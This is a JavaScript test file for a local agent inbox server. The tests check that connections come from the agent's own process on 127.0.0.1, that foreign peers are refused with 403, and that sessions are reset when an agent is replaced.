test("L1. the peer check needs both addresses to be 127.0.0.1 and exactly one matching row", async () => {
  const { createPeerCheck } = await import("../main/peer-process.mjs");
  const row = (la, ra, inode) => ` 0: ${la}:C350 ${ra}:1F90 01 00000000:00000000 00:00000000 00000000 1000 0 ${inode} 1\n`;
  const proc = (tcp) => ({
    readFile: async (p) => (p === "/proc/net/tcp" ? `h\n${tcp}` : "100 (x) S 1 1"),
    readdir: async (p) => (p === "/proc" ? ["100"] : ["3"]),
    readlink: async () => "socket:[555]",
  });
  const sock = { remotePort: 0xc350, localPort: 0x1f90, remoteAddress: "127.0.0.1", localAddress: "127.0.0.1" };
  const run = (tcp, s = sock) => createPeerCheck({ agentPid: () => 100, proc: proc(tcp), platform: "linux" })({ socket: s, taskId: "T" });
  assert.equal(await run(row("0100007F", "0100007F", 555)), "ok");
  assert.equal(await run(row("0200007F", "0100007F", 555)), "unknown", "the same source port from another address is not this connection");
  assert.equal(await run(row("0100007F", "0100007F", 555) + row("0100007F", "0100007F", 556)), "unknown", "two rows: not told apart");
  assert.equal(await run(row("0100007F", "0100007F", 555), { ...sock, remoteAddress: "127.0.0.2" }), "unknown");
});

test("L2. a connection whose peer is foreign is answered 403 before it is counted, and pauses and replaces nothing", async (tt) => {
  let verdict = "ok";
  const { t, server, o, agent } = await withServer(tt, { peer: async () => verdict });
  const h = await t.armed();
  verdict = "foreign";
  const thief = await init(server.url, o.token);
  assert.equal(thief.status, 403);
  assert.equal(thief.sid, null);
  assert.equal(t.hv.of("T").state, "armed", "a stranger cannot pause the handover");
  assert.equal(server.sessionsOf("T").issued, 1, "it was not counted");
  assert.deepEqual(server.liveSessions("T"), [agent.sid]);
  verdict = "unknown";
  await t.hv.arm(h.id, t.assertProof).catch(() => {});
  // an "unknown" one is still counted and refused while a handover exists (409), as before
  assert.equal((await init(server.url, o.token)).status, 409);
});

test("L2. before any handover, a foreign connection does not spoil the count, and an unknown one refuses arming", async (tt) => {
  let verdict = "foreign";
  const { t, server, o } = await withServer(tt, { peer: async () => verdict });
  assert.equal(server.sessionsOf("T").issued, 0, "the agent's own first connection here was foreign too: refused");
  verdict = "ok";
  const agent = await init(server.url, o.token);
  assert.equal(agent.status, 200);
  const h = await t.started();
  verdict = "foreign";
  assert.equal((await init(server.url, o.token)).status, 403);
  await t.hv.arm(h.id, t.assertProof);
  assert.equal(t.hv.of("T").state, "armed");
});

test("L5. when a task's agent is replaced, the old process's connections are dropped so the new one can be armed", async (tt) => {
  const { t, server, o, agent } = await withServer(tt);
  assert.equal(server.sessionsOf("T").issued, 1);
  server.reset("T"); // what the fleet does after switching away from Claude Code and back
  assert.deepEqual(server.liveSessions("T"), []);
  assert.equal((await call(server.url, o.token, agent.sid, "handover_status", {})).status, 404, "the old session id is dead");
  const again = await init(server.url, o.token);
  assert.equal(server.sessionsOf("T").issued, 1);
  const h = await t.started();
  await t.hv.arm(h.id, t.assertProof);
  assert.ok(!(await call(server.url, o.token, again.sid, "handover_read", { tabId: t.hv.of("T").tab.id })).body.result.isError);
});

test("L5. the engine tells the inbox when it replaces an agent", () => {
  const fleet = readFileSync(new URL("../../../packages/engine/src/fleet.mjs", import.meta.url), "utf8");
  assert.match(fleet, /old\.close\(\);[\s\S]{0,300}this\.resetInbox\?\.\(\)/);
  assert.match(readFileSync(new URL("../main/index.mjs", import.meta.url), "utf8"), /reset: \(id\) => inboxMcp\.reset\(id\)/);
});
